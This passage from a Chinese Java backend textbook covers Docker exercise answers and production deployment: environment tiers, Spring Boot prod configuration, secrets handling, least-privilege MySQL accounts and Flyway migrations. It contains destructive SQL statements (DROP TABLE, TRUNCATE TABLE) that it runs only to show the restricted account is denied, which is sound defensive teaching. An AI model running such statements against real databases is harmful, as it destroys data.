不过这并没有让检查“更严格”： `mysqladmin ping` 即使认证失败也返回 0（51.13.3 节的实测），带不带密 码结果都一样，反而让密码出现在容器的进程列表中。真想同时验证账号可用，应改用 `mysql -uroot -` `p"$$MYSQL_ROOT_PASSWORD" -e "SELECT 1"` 这类真正执行查询的命令，并接受它的代价。 **练习 51-17 解答**　参考结论（数值以你的实际结果为准）：单阶段镜像的基础是 `maven:3.9-eclipse-` `temurin-21` ，压缩后约 245 MB，里面有完整的 JDK 和 Maven； `docker image history` 中最大的一层通常 是 `RUN mvn ...` 那一层，因为它包含了一百多 MB 的本地仓库（笔者用空仓库模拟时，下载的依赖约 126 MB），之后还有 `target/` 中的类文件和约 42 MB 的 fat jar。多阶段镜像的基础是压缩后约 115 MB 的 JRE 镜像，只多了一个几 KB 的用户层和约 42 MB 的 jar 层。差异主要来自三部分：JDK 与 Maven、本地仓库、 构建产物与源码。结论：运行时不需要的东西都不应该进入最终镜像，多阶段构建让镜像更小、更安全，也让 镜像内容不依赖构建者的电脑。

**练习 51-18 解答**　预期结果：第一次重复构建什么都没改，所有步骤显示 `CACHED` ，几秒钟完成；只改一个 Java 文件时， `COPY pom.xml` 和依赖下载两步仍是 `CACHED` ，从 `COPY src` 开始重新执行，耗时主要是编译打 包（笔者在本机用已缓存的依赖离线打包约 20 秒）；改了 `pom.xml` 时，从依赖下载这一步开始全部重新执 行，耗时最长（笔者用空仓库下载依赖约 2 分钟）。换成 `COPY . .` 的写法后，后两种修改的耗时几乎相 同，因为任何文件变化都会让依赖层失效。实验应当得出结论：日常开发中最频繁的是“只改代码”，正确的 指令顺序把这种情况下的构建时间从“下载依赖 + 打包”缩短为“只打包”。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**PHASE 8 · DEVOPS & DEPLOYMENT · 运维与部署**

## 第 52 章

# 部署上线：从 JAR 到生产环境

_Chapter 52 · Production Deployment_

**本章学习目标**

- 画出从源代码到线上服务的完整链路（制品链路与请求链路），说出每一环出错时去哪里查。
- 为 dev、test、staging、prod 设计配置分层，用 `application-prod.yml` 与环境变量覆盖管理生产 配置，并保证密码和密钥不进仓库。
- 用 Flyway 管理数据库结构的演进，解释 `flyway_schema_history` 与 checksum 校验，处理迁移失 败、回滚兼容与“手工改库”带来的问题。
- 为生产环境选择 JVM 启动参数（堆、GC 日志、OOM 现场、时区、编码），并用 `jcmd` 等工具确 认它们真的生效。
- 用 systemd 托管 Spring Boot 应用，逐行解释单元文件，配合日志滚动、journald 与集中式日志查 看日志。
- 配置 Nginx 反向代理（转发头、上传限制、超时、gzip、负载均衡、HTTPS），独立排查 413、 502、504 与“客户端 IP 全是 127.0.0.1”。
- 设计一次可回滚的发布：部署脚本、健康检查、优雅停机、滚动更新与回滚手册，并按上线检查清单 逐项验收。
- 用 `mysqldump` 完成备份，并真正做一次恢复演练。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 2 章（IP、端口与 DNS）；第 13 章（时区与 UTC，13.11 节）；第 15 章（JVM 内 存、GC 与常用参数）；第 17 章（密钥误提交到 Git 的后果）；第 18 章（Maven 打包）；第 25 章（HikariCP 连接池）；第 26 章（状态码与 HTTPS）；第 30 章（外部化配置、Profiles 与打包运 行，30.9、30.10、30.14 节）；第 36 章（日志文件与滚动策略）；第 50 章（Linux 命令与 systemd）；第 51 章（Docker 与 Compose）。
- **本章解决的问题**：代码写完、测试通过之后，怎样把它变成一个稳定、安全、出了问题能排查、发错 了能回滚的线上服务。
- **后续应用**：第 53 章把本章的手工步骤交给 CI/CD 流水线；第 54 章在健康检查的基础上做指标监控 与告警；第 59 章做性能优化；第 61 章的排障手册大量引用本章的命令；第 65 章把 LearnHub 部 署上线。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.1 部署全景：一个 jar 怎样变成线上服务 MUST KNOW

### 52.1.1 两条链路：制品链路与请求链路

“部署”这个词听起来像一个动作，其实它是两条链路。第一条是**制品链路**：源代码怎样一步步变成服务器上 正在运行的进程。

**Source Code 源代码**

Git 仓库中的 Java 代码、配置文件、Flyway 脚本

git clone 或 CI 检出

**Maven Build 构建**

mvn clean package：编译、运行测试、打包

target/minimall-1.0.0.jar

**JAR 制品**

包含全部依赖的可执行 fat jar（第 18、30 章）

scp 上传或 CI 推送

**Linux Server 服务器**

/opt/minimall/releases/1.0.0/minimall.jar

systemd 按单元文件启动

**Java Runtime 运行时**

JDK 21：堆大小、GC 日志、时区、编码

java -jar

**Application 应用**

Spring Boot 内嵌 Tomcat，只监听 127.0.0.1:8080

第二条是**请求链路**：用户的一次请求怎样穿过网络到达你的代码，再访问数据库和中间件。

DNS 查询域名

用户浏览器或 App minimall.example.com

MySQL 8.4

|  | HTTPS 443 | Nginx | HTTP 127.0.0.1:8080 | Spring Boot |  |
| --- | --- | --- | ---: | --- | --- |
|  |  | TLS 终止与反向代理 |  |  |  |
|  |  |  |  | MiniMall | Redis 7.4 |
|  |  | systemd 与 journald |  |  |  |
| 运维 SSH 22 |  | 进程与日志 |  |  | RabbitMQ 4.1 |

进程与日志

两条链路交汇在服务器上：systemd 让进程一直活着，Nginx 把外部流量交给进程，进程按配置连接数据 库。出了问题，先判断在哪条链路的哪一环：页面打不开，是 DNS、安全组、Nginx 还是应用？应用起不 来，是配置、迁移还是 JVM？

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 52.1.2 部署要管好的五样东西

| **对象** | **要回答的问题** | **本章对应内容** |
| --- | --- | --- |
| 制品 | 线上跑的到底是哪个版本？能不能换回上一个？ | 52.12 版本目录、 `/actuator/info` |
| 配置 | 生产库地址、密码、开关从哪里来？ | 52.2–52.3 |
| 数据 | 表结构怎样升级？数据丢了怎么办？ | 52.4、52.15 |
| 进程 | 谁启动它、崩溃后谁拉起、日志去哪？ | 52.5–52.7、52.13 |
| 流量 | 请求怎样进来？怎样不中断地切换版本？ | 52.8–52.12 |

**开发者思维** **为什么后端工程师要懂部署** 很多同学觉得部署是运维的事。可是线上故障的现场往往在部署环节：配置漏了一项、迁移脚本改坏 了、Nginx 超时比接口还短、时区差了 8 小时。写代码的人最清楚“这个接口要跑多久”“这个配置缺 了会怎样”，如果不懂部署，就只能把问题描述成“线上不行，本地可以”。实习生和初级工程师在面 试中被问到“你的项目是怎么部署的”，考的正是这种从代码到线上的整体视角。

### 52.1.3 本章的示例工程与验证环境

本章配套工程位于 配套源码/章节示例`/ch52-deployment/` ，是一个精简版 MiniMall：只保留商品查询接口、 诊断接口、Actuator 和 Flyway，把篇幅留给部署本身。

`ch52-deployment/` ` ├── pom.xml                          `版本号`  1.0.0 `，打出`  minimall-1.0.0.jar `

`├── src/main/java/.../controller/   ProductController`、`DiagnosticsController` `├── src/main/resources/`

` │   ├── application.yml              `所有环境共用的默认值 ` │   ├── application-dev.yml          `本地开发

` │   ├── application-prod.yml         `生产环境（不含任何密码） `│   └── db/migration/               V1__init.sql`、`V2__...`、`V3__...`

`└── deploy/` `     ├── nginx/                      minimall.conf `（`HTTPS`）与`  HTTP  `版本

`     ├── systemd/                    minimall.service `、`minimall.env.example` `     └── scripts/                    deploy.sh `、`rollback.sh`、`backup-mysql.sh`

为了让示例聚焦部署，数据访问用 Spring 自带的 `JdbcClient` ，完整的 MiniMall 用 MyBatis（第 33 章）， 部署方式完全相同。 `DiagnosticsController` 提供几个只在诊断开关打开时才注册的接口，用来观察应用“看 到”的请求、JVM 参数和时间，后面的实验都会用到它。

本章的输出分两类。能在本机运行的都是真实结果：Spring Boot 3.5.16 与 Flyway 11.7.2 连接 MySQL 8.4，Nginx 1.30.6（Windows 官方版，本章用到的指令与 Linux 版、与本书基线 1.28 相同，少数默认值的 变化见 52.9.3 节）做反向代理， `mysqldump` 做备份与恢复；验证时换了端口，对应关系见下表。只能在 Linux 服务器上运行的命令（systemd、certbot、ufw、云控制台）按官方文档书写，标注为“示例输出”。

| **正文中的端口** | **用途** | **笔者验证时** |
| ---: | --- | --- |
| 8080 | 应用业务端口 | 18052（第二个实例 18252） |
| 8081 | Actuator 管理端口 | 18352（第二个实例 18452） |
| 80 / 443 | Nginx HTTP / HTTPS | 18152 / 18552 |

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

| **正文中的端口** | **用途** | **笔者验证时** |
| ---: | --- | --- |
| 3306 | MySQL | 13306（专用验证实例） |

### 52.2 环境划分：dev / test / staging / prod MUST KNOW

一个后端服务从开发到上线，通常经过四类环境：

| **环境** | **用途** | **使用者** | **数据** |
| --- | --- | --- | --- |
| dev 开发 | 写代码、调试 | 开发者本人 | 本机 MySQL、种子数据 |
| test 测试 | 功能测试、联调、自动化测试 | 测试工程师、前后端 | 构造的测试数据 |
| staging 预发布 | 上线前的最后彩排 | 发布负责人 | 尽量接近生产（脱敏后的副本） |
| prod 生产 | 服务真实用户 | 用户 | 真实数据，禁止随意操作 |

|  | **dev 开发** 合并代码 **test 测试** | 同一个 jar | **staging 预发布** | 同一个 jar | **prod 生产** |
| --- | --- | --- | --- | --- | --- |
|  | 本机运行 功能验证 |  | 生产彩排 |  | 真实用户 |
| **通俗理解** | **排练、彩排与正式演出** |  |  |  |  |

dev 像在家背台词，test 像在排练厅对戏，staging 像演出前一天的带妆彩排（同样的舞台、灯光、服 装），prod 才是观众入场。彩排的意义在于“除了观众，什么都一样”，换一套舞台彩排，顺利也说明 不了什么。

回到技术上：staging 应该与 prod 使用相同的操作系统、JDK 版本、Nginx 配置、 `prod` profile 和部

署脚本，只是连接的是另一套数据库和中间件。差异越少，彩排越有价值。

各环境之间要做到**隔离**：独立的数据库实例（至少是独立的库和账号），独立的 Redis 与 RabbitMQ virtual

host，独立的密钥（测试环境的 JWT 密钥泄露不能影响生产），网络上测试服务器不能访问生产库。最容易 出事故的是“图方便，让测试环境连生产库看看数据”，一次误操作的测试脚本就能清空真实订单。

**最佳实践** **一次构建，逐级晋升**

同一个 jar 从 test 一路晋升到 prod，每个环境只换配置，不重新打包。如果在上线前重新执行 `mvn` `package` ，依赖版本、构建机器上的 JDK、甚至某个刚合并的提交都可能悄悄变了，测试过的就不是上线 的。第 53 章的 CI/CD 流水线会把“构建一次、到处部署”固化下来：构建产物存入制品库，各环境都 从制品库拉取同一个版本。

### 52.3 生产配置：同一个 jar，不同的环境 MUST KNOW

### 52.3.1 配置分层：application.yml 与 application-prod.yml

第 30 章讲过， `application.yml` 放所有环境共用的默认值， `application-{profile}.yml` 只写这个环境与默

认值不同的部分（30.10 节）。下面是本章工程的两份核心配置：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**src/main/resources/application.yml** **YAML**

spring: application:

 name: minimall profiles:

 default: dev _# 没有激活任何 profile 时按 dev 运行_ lifecycle:

 timeout-per-shutdown-phase: 30s flyway:

 locations: classpath:db/migration servlet:

 multipart:

| max-file-size: | 10MB | _# 单个文件上限（默认 1MB）_ |
| --- | ---: | --- |
| max-request-size: | 10MB |  |
| server: |  |  |
| port: 8080 |  |  |
| shutdown: graceful |  | _# 3.4 起已是默认值，显式写出便于阅读_ |

management: endpoints:

 web: exposure:

 include: health,info endpoint:

 health: 

| show-components: | always |  |  |  |  |  |
| --- | --- | --- | --- | --- | --- | --- |
| probes: |  |  |  |  |  |  |
| enabled: true |  | _#_  | _提供_ |  _/actuator/health/liveness_  | _与_ |  _/readiness_ |

 group: readiness:

 include: readinessState,db _# 数据库连不上时不接流量_ minimall:

 diagnostics: enabled: false _# 诊断接口默认关闭_

**src/main/resources/application-prod.yml** **YAML**

spring: datasource:

 _# 地址不是秘密，可以写在这里；部署时也可以用 SPRING\_DATASOURCE\_URL 覆盖_ url: jdbc:mysql://db.minimall.internal:3306/minimall?serverTimezone=UTC&characterEncoding=utf8 username: minimall\_app _# 只有增删改查权限的应用账号_ password: ${DB\_PASSWORD} _# 没有默认值_

 hikari: maximum-pool-size: 20

 connection-timeout: 3000 _# 毫秒_ max-lifetime: 1800000 _# 毫秒（30 分钟）_ flyway:

 user: minimall\_migrator _# 有 DDL 权限的迁移账号，只给 Flyway 用_ password: ${FLYWAY\_PASSWORD}

server: address: 127.0.0.1 _# 只监听本机：外部流量必须经过 Nginx_ forward-headers-strategy: native _# 由 Tomcat 处理 X-Forwarded-\* 请求头_ tomcat:

 remoteip: internal-proxies: '127\\.0\\.0\\.1' _# 只信任本机的 Nginx（正则表达式）_ management:

 server: port: 8081 _# 管理端口与业务端口分开_ address: 127.0.0.1 _# 只能在服务器本机访问_ logging:

 file:

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线 name: /var/log/minimall/minimall.log

 logback: rollingpolicy:

 max-file-size: 100MB max-history: 14

 total-size-cap: 5GB threshold:

 console: WARN _# 控制台（journald）只收 WARN 及以上_

这份 application-prod.yml 可以放心提交到 Git，因为里面**没有一个秘密**：库地址和账号名不是秘密，密码 只有占位符。每一项后面的章节都会解释，这里先看整体思路：生产环境比默认值多了“安全收口”（只监听 本机、管理端口独立）、“代理感知”（转发头）、“分权”（应用账号与迁移账号分开）和“日志落盘”。 spring.profiles.default: dev 表示“没有激活任何 profile 时按 dev 运行”，本地开发不用参数就能启 动，生产则必须显式激活 prod ；它只在没有任何 profile 被激活时才生效，语义上比在 jar 里写死 spring.profiles.active: dev 更准确。副作用是测试也会落到 dev，所以配套工程中“诊断接口默认关闭” 的测试用 @ActiveProfiles("test") 明确了环境。

**调试训练** **本地好好的，上了生产就启动失败** **现象（Symptom）**：开发同学按运维的建议，在 application-prod.yml 中给连接池加了“拿不到连接 最多等 3 秒”的配置，本地测试全部通过。第一次用 prod profile 启动时，应用直接退出。 **错误信息（Error Message）**：笔者当时的写法是 connection-timeout: 3s 、 max-lifetime: 30m ，真 实输出：

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* APPLICATION FAILED TO START

\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\* Description:

Failed to bind properties under 'spring.datasource.hikari.connection-timeout' to long: Property: spring.datasource.hikari.connection-timeout

 Value: "3s" Origin: class path resource \[application-prod.yml\] from minimall-1.0.0.jar - 9:27 Reason: failed to convert java.lang.String to long (caused by

 java.lang.NumberFormatException: For input string: "3s")

**可能原因（Possible Causes）**：1. 配置项写错了名字或位置；2. 值的类型不对；3. 这份配置文件只在 生产环境才会被加载，从来没有被验证过。

**排查过程（Investigation）**：1. 报错已经给出了属性名、值、来源文件和行列号（ 9:27 ），先看这一 行。2. 对照第 30 章的经验， spring.lifecycle.timeout-per-shutdown-phase 写成 30s 没有问题，为 什么这里不行？查看 HikariCP 的 HikariConfig ： setConnectionTimeout(long) 的参数是毫秒数。 Spring Boot 把 spring.datasource.hikari.\* 直接绑定到 HikariDataSource 的属性上，类型是 long 而不是 Duration ，所以 3s 无法转换。

**根本原因（Root Cause）**：两层原因。直接原因是 spring.datasource.hikari.\* 的时间单位是毫秒 数，不支持 3s 这种写法；根本原因是 prod 配置“只在生产才第一次被加载”，本地、测试都没有激 活 prod，问题被带到了线上。

**修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**YAML**

spring: datasource:

 hikari:

| connection-timeout: 3000 | _#_  | _毫秒_ |
| --- | --- | --- |
| max-lifetime: 1800000 | _#_  | _毫秒（30 分钟）_ |
| **预防（Prevention）**：staging 必须用  |  | prod profile 启动（只替换地址和密钥），让生产配置先在彩排 |

### 中被加载一次；CI 中加一个“用 prod profile 启动到失败或成功为止”的检查（第 53 章）；写配置时 看清属性的类型，不确定时在 IDE 中按住 Ctrl 点击属性名查看元数据。

## 52.3.2 环境变量覆盖：SPRING\_PROFILES\_ACTIVE 与 SPRING\_DATASOURCE\_URL

### 第 30.9.4 节讲过环境变量的命名规则：点号换成下划线、删除连字符、全部大写。生产环境最常用的就是下 面几个：

| **环境变量** | **对应配置项** | **作用** |
| --- | --- | --- |
| SPRING\_PROFILES\_ACTIVE | spring.profiles.active | 激活 prod |
| SPRING\_DATASOURCE\_URL | spring.datasource.url | 覆盖库地址 |
| SPRING\_DATASOURCE\_USERNAME | spring.datasource.username | 覆盖账号 |
| DB\_PASSWORD | 占位符 ${DB\_PASSWORD} | 提供密码 |
| SERVER\_PORT | server.port | 换端口 |

### 环境变量的优先级高于 jar 内的所有配置文件（30.9.2 节），所以运维不改 jar、不改 yml，只靠环境变量就 能决定“这个 jar 连哪个库”。在 Linux 服务器上，这些变量写在 systemd 的环境文件中（52.6.3 节）：

**/etc/minimall/minimall.env（示例，真实文件权限 600）** **INI**

SPRING\_PROFILES\_ACTIVE=prod SPRING\_DATASOURCE\_URL=jdbc:mysql://10.0.1.20:3306/minimall?serverTimezone=UTC&characterEncoding=utf8 DB\_PASSWORD=change-me

FLYWAY\_PASSWORD=change-me

笔者在本机用同样的方式启动：激活 prod ，用 SPRING\_DATASOURCE\_URL 把库地址换成验证用的 book\_ch52 ，用 SPRING\_DATASOURCE\_USERNAME 和 SPRING\_FLYWAY\_USER 换成笔者建的两个账号，密码由 DB\_PASSWORD 、 FLYWAY\_PASSWORD 提供， SERVER\_PORT=18052 。日志文件中的关键几行（真实输出，节选；为 了排版省略了行首的时间戳和应用名 \[minimall\] ，本章后面的日志也会按需省略）：

INFO 76264 --- \[main\] c.example.minimall.MiniMallApplication : Starting MiniMallApplication v1.0.0 using Java 21.0.12.1 with PID 76264

INFO 76264 --- \[main\] c.example.minimall.MiniMallApplication : The following 1 profile is active: "prod"

INFO 76264 --- \[main\] org.flywaydb.core.FlywayExecutor : Database: jdbc:mysql://127.0.0.1:13306/book\_ch52?serverTimezone=UTC&characterEncoding=utf8 (MySQL 8.4) INFO 76264 --- \[main\] o.s.b.w.embedded.tomcat.TomcatWebServer : Tomcat started on port 18052 (http) with context path '/'

INFO 76264 --- \[main\] c.example.minimall.MiniMallApplication : Started MiniMallApplication in 6.691 seconds (process running for 7.509)

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

`Database:` 一行证明 jar 内写的 `db.minimall.internal` 已经被环境变量覆盖。上线后第一件事就是看这几 行：版本号对不对、profile 对不对、连的库对不对。

**开发者思维** **什么写进 yml，什么交给环境变量** 判断标准是“是否随环境变化”和“是否是秘密”。随环境变化但不是秘密的（库地址、线程数、开 关）写进 profile 文件，评审时人人可见；秘密（密码、密钥、AccessKey）一律来自环境变量或密钥服 务；临时调整（如把某个包的日志调成 DEBUG）用命令行参数或 Actuator，用完即撤。别把几十个普 通配置都塞进环境变量，否则没人说得清线上到底是什么配置。

### 52.3.3 密钥不进仓库

第 17 章演示过：密码一旦提交进 Git，就算下一次提交删掉，它也永远留在历史里。生产密钥的常见来源有 三种，安全性和复杂度依次递增：

1. **服务器上的环境文件**： `/etc/minimall/minimall.env` ，属主 root、权限 600，由 systemd 读取后注入进 程（52.6.3 节）。小团队最常用。
2. **配置树（configtree）**：Docker Secrets 和 Kubernetes Secret 会把每个密钥挂载成一个文件，文件名 是键、内容是值。Spring Boot 用 `spring.config.import=optional:configtree:/run/secrets/` 读取。笔 者把两个密码分别写进 `DB_PASSWORD` 和 `FLYWAY_PASSWORD` 两个文件（ `echo` 写入，末尾带换行符），不设 置同名环境变量启动，readiness 返回 `{"status":"UP",...}` ，说明末尾的换行被自动去掉了；再额外设 置一个错误的 `DB_PASSWORD` 环境变量启动，数据库组件立即变成 `DOWN` 。这说明**环境变量的优先级高于** **configtree**，服务器上残留的同名变量会悄悄覆盖你的密钥文件。
3. **密钥管理服务**：HashiCorp Vault、云厂商的 KMS 与凭据管理服务。密钥集中存放、有访问审计、可以 定期自动轮换，适合规模较大的团队。

无论哪种方式，都要配合几条纪律： `.gitignore` 中排除 `*.env` 、 `application-local.yml` 这类本地文件；仓 库里只放 `minimall.env.example` 这样的模板；密钥一旦泄露（提交进仓库、贴进聊天群、打印进日志），**唯** **一正确的处理是立即轮换**，而不是“把那次提交删掉”。

**调试训练** **忘了提供 DB\_PASSWORD，报错却是“密码错误”** **现象（Symptom）**：新服务器上部署 MiniMall，环境文件里漏写了 `DB_PASSWORD` 。按理说应用应该报 “缺少配置”并拒绝启动，结果它启动成功了，第一个请求才返回 500。

**错误信息（Error Message）**：笔者在不设置 `DB_PASSWORD` 的情况下复现，真实日志（节选）：

```
INFO 222968 --- [main] c.example.minimall.MiniMallApplication   : Started MiniMallApplication    in 7.221 seconds (process running for 8.081)
ERROR 222968 --- [http-nio-127.0.0.1-18052-exec-1] o.a.c.c.C.[.[.[/].[dispatcherServlet]    :    Servlet.service() for servlet [dispatcherServlet] ... threw exception [Request processing    failed: ...]
java.sql.SQLException: Access denied for user 'ch52_app'@'localhost' (using password: YES)
```

**可能原因（Possible Causes）**：1. 密码确实写错了；2. 账号的主机限制不匹配；3. 密码根本没有提 供，应用用了别的值。

**排查过程（Investigation）**：1. 注意 `using password: YES` ：应用确实发送了一个密码。可是环境文件 里根本没有这个变量，密码从哪来？2. 笔者做了一个实验：临时把数据库账号的密码改成字面量

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

`${DB_PASSWORD}` （就是这 14 个字符），在不设置环境变量的情况下启动，接口竟然查出了商品。对迁 移账号做同样的实验，Flyway 也用 `${FLYWAY_PASSWORD}` 这串字面量登录成功并完成了迁移。 **根本原因（Root Cause）**：Spring Boot 把配置绑定到 `@ConfigurationProperties` 对象 （ `DataSourceProperties` 、 `FlywayProperties` 都是）时，解析不了的占位符会**原样保留**，不会报错。于 是密码变成了字符串 `${DB_PASSWORD}` ，数据库自然拒绝登录。连接池又是懒初始化的，启动时没人用数 据库，所以应用“健康”地启动了。（用 `@Value("${DB_PASSWORD}")` 注入的值才会在启动时报 `Could` `not resolve placeholder` 。）

**修复（Fix）**：在环境文件中补上 `DB_PASSWORD` ， `sudo systemctl restart minimall` 。 **预防（Prevention）**：三道防线。第一，部署脚本在启动前检查环境文件，必需的键缺一个就终止（练 习 52-10）。第二，把 `db` 加入 readiness 健康组（本章配置已经这样做），数据库登录失败时 readiness 返回 503，部署脚本和负载均衡就不会把流量放进来（52.13 节）。第三，对自己定义的密钥 类配置（如第 41 章的 `JwtProperties` ），除了 `@NotBlank` ，还要校验它不是以 `${` 开头的未解析占位 符，或者校验长度。

### 52.3.4 生产配置检查清单

| **检查项** | **怎样确认** |
| --- | --- |
| 激活了 `prod` profile | 启动日志 `The following 1 profile is active: "prod"` |
| 连接的是生产库、账号是应用账号 | 启动日志中 Flyway 的 `Database:` 行； `SHOW PROCESSLIST` |
| 密码、密钥全部来自环境文件或密钥服务 | `grep -rn password src/main/resources` 只看到占位符 |
| 诊断、调试类接口已关闭 | 访问 `/api/debug/...` 返回 404 |
| 只监听本机，管理端口不对外 | `ss -tlnp` 显示 `127.0.0.1:8080` 、 `127.0.0.1:8081` |
| 日志写入文件且有滚动上限 | 存在 `/var/log/minimall/minimall.log` ，配置了 `total-size-cap` |
| 时区、编码统一 | 启动日志时间戳以 `Z` 结尾； `jcmd <PID> VM.system_properties` （52.5 节） |
| 上传大小、超时与 Nginx 一致 | 对照 52.9.5、52.9.6 节 |

### 52.4 数据库配置与 Flyway 迁移 MUST KNOW

### 52.4.1 生产库账号：最小权限 MUST KNOW

开发时我们习惯用一个“什么都能做”的账号连数据库。生产环境要反过来：**每个使用者只拿到完成工作所需** **的最小权限（Least Privilege）**。原因很现实：应用一旦出现 SQL 注入（第 43 章），攻击者拿到的就是应 用账号的权限；运维手滑在错误的窗口执行了 `DROP` ，后果取决于那个账号能不能 `DROP` 。 MiniMall 生产库至少分出三个账号：

**生产库账号（**` 10.0.1.%  `**是应用服务器所在的内网网段）** **SQL** ` --  `_应用账号：只能增删改查_

`CREATE` `USER` `'minimall_app'`@`'10.0.1.%' IDENTIFIED BY` '由密钥管理生成的强密码'; `GRANT` `SELECT`, `INSERT`, `UPDATE`, `DELETE` `ON minimall.* TO` `'minimall_app'`@`'10.0.1.%'`;

` --  `_迁移账号：能改表结构，只给_`  Flyway  `_使用_

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

CREATE USER 'minimall\_migrator'@'10.0.1.%' IDENTIFIED BY '另一个强密码'; GRANT SELECT, INSERT, UPDATE, DELETE, CREATE, ALTER, DROP, INDEX, REFERENCES,

 CREATE VIEW, SHOW VIEW, TRIGGER, CREATE ROUTINE, ALTER ROUTINE, EXECUTE, LOCK TABLES ON minimall.\* TO 'minimall\_migrator'@'10.0.1.%';

_-- 备份账号：只读，见 52.15 节_

### 笔者在验证库上按同样的权限建了 ch52\_app 和 ch52\_migrator ，再用应用账号尝试三条危险语句（ DROP TABLE products 、 ALTER TABLE products ADD COLUMN x INT 、 TRUNCATE TABLE orders ），真实输出：

ERROR 1142 (42000) at line 1: DROP command denied to user 'ch52\_app'@'localhost' for table 'products'

ERROR 1142 (42000) at line 1: ALTER command denied to user 'ch52\_app'@'localhost' for table 'products'

ERROR 1142 (42000) at line 1: DROP command denied to user 'ch52\_app'@'localhost' for table 'orders'

### 第三条值得记住： TRUNCATE 需要的是 DROP 权限，所以应用账号也清不了表。不过最小权限挡不住“忘了写 WHERE 的 DELETE”，那要靠备份（52.15 节）。

应用账号没有 DDL 权限，Flyway 还怎么建表？ application-prod.yml 中的 spring.flyway.user 和 spring.flyway.password 就是答案：设置了它们，Spring Boot 会为 Flyway 单独创建一个数据源，用迁移 账号执行迁移；业务代码的连接池仍然使用应用账号。52.4.5 节的迁移历史中， installed\_by 一列显示的正 是 ch52\_migrator 。

## 52.4.2 连接池参数 SHOULD KNOW

### 第 25 章讲过连接池的原理，生产环境关注下面几项（ spring.datasource.hikari.\* ，时间单位都是毫秒，

### 52.3.1 节的调试训练就栽在这里）：

| **配置项** | **默认值** | **生产建议** |
| --- | ---: | --- |
| maximum-pool-size | 10 | 按压测确定；所有实例之和不超过 MySQL max\_connections （默认 151）减去预留 |
| minimum-idle | 等于最大值 | 一般保持默认，即固定大小的池 |
| connection-timeout | 30000 | 3000 左右：拿不到连接就快速失败，别让请求排队 30 秒 |
| max-lifetime | 1800000 | 必须小于 MySQL 的 wait\_timeout （笔者实例为 28800 秒）和中间网络设备的空闲超时 |

### 池子不是越大越好。两台应用服务器各开 20 个连接，数据库就要同时服务 40 个连接；再加上后台任务和运 维连接，很容易顶到上限。第 59 章会用压测数据讨论怎样确定池的大小。

## 52.4.3 为什么需要数据库版本管理 MUST KNOW

没有工具时，表结构的变更是这样进入生产的：开发者把本地执行过的 ALTER TABLE 贴到群里，上线那天运 维从聊天记录里翻出几条 SQL，按自己理解的顺序执行。结果往往是：某条漏了，新版本启动后报 Unknown column ；测试库和生产库悄悄不一样，没人说得清差在哪；想新建一套环境，没有完整、有序的脚本可以重 放。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**数据库迁移工具（Database Migration Tool）**把表结构的每一次变更写成一个带版本号的脚本，和代码一 起放进 Git，由工具按版本顺序自动执行，并在数据库里记录“已经执行到哪一版”。Java 生态最常用的是 Flyway 和 Liquibase，Spring Boot 对两者都有自动配置，本书使用 Flyway（Spring Boot 3.5.16 管理的版 本是 11.7.2）。

| **通俗理解** |  |  |  | **数据库的 Git 提交历史** |  |  |  |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Git 记录了代码从第一行到现在的每一次修改，任何人克隆仓库都能得到同样的代码。Flyway 为数据库 |  |  |  |  |  |  |  |
| 做同样的事： |  | `V1` | 、 | `V2` | 、 | `V3` |  像一次次提交， `flyway_schema_history` 表像数据库自己的 `git log` 。新 |

环境从空库开始依次执行所有脚本，就能得到和生产一模一样的表结构。 不同之处在于：Git 的历史可以改写，数据库的历史不能。已经在生产执行过的脚本，就像已经发生的事 实，只能用新的脚本去修正，不能回头改旧脚本（52.4.6 节）。

### 52.4.4 Flyway 的工作流程与命名规则 MUST KNOW

引入依赖即可启用。新版本的 Flyway 把各数据库的支持拆成了单独的模块，MySQL 需要同时引入 `flyway-` `mysql` ，版本都由 Spring Boot 管理：

`pom.xml`**（节选）** **XML** `<dependency>`

```
  <groupId>org.flywaydb</groupId>
  <artifactId>flyway-core</artifactId>
</dependency><dependency>
  <groupId>org.flywaydb</groupId>
  <artifactId>flyway-mysql</artifactId>
</dependency>
```

**版本说明** **Spring Boot 4 需要 spring-boot-starter-flyway** 上面的写法以本书基线 Spring Boot 3.5 为准：类路径上有 `flyway-core` ，启动时就会执行迁移。 Spring Boot 4 把 Flyway 的自动配置拆进了单独的模块，必须改为引入 `spring-boot-starter-flyway` （MySQL 仍需 `flyway-mysql` ）。附录 D 实测：4.1.2 上只有 `flyway-core` 时迁移不会执行，日志中也 没有任何 Flyway 输出，直到第一次查询才报表不存在。52.4.8 节用到的 `FlywayMigrationStrategy` 也 随之换了包，从 `org.springframework.boot.autoconfigure.flyway` 移到了

`org.springframework.boot.flyway.autoconfigure` （附录 D“其他改了包名的类”），原来的 import 在 4.1.2 上编译报 `package org.springframework.boot.autoconfigure.flyway does not exist` 。

应用启动时，Flyway 在连接池、MyBatis 等组件使用数据库之前执行迁移，流程如下：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

Spring Boot 启动 Flyway MySQL

创建数据源后立即执行 migrate

|  | 获取迁移锁，防止多个实例同时迁移 |
| --- | --- |

读取 flyway\_schema\_history，没有就创建

扫描 classpath:db/migration 中的脚本

校验：已执行脚本的 checksum 是否一致

按版本号顺序执行尚未执行的脚本

每执行一个，写入一行历史记录

迁移完成，继续启动，否则启动失败

### 脚本放在 `src/main/resources/db/migration/` ，文件名必须遵守固定格式：

| **文件名** | **类型** | **说明** |
| --- | --- | --- |
| `V1__init.sql` | 版本化迁移 | `V` + 版本号 + **两个下划线** + 描述；只执行一次 |
| `V2__add_products_merchant_id.sql` | 版本化迁移 | 描述中的下划线显示为空格： `add products merchant id` |
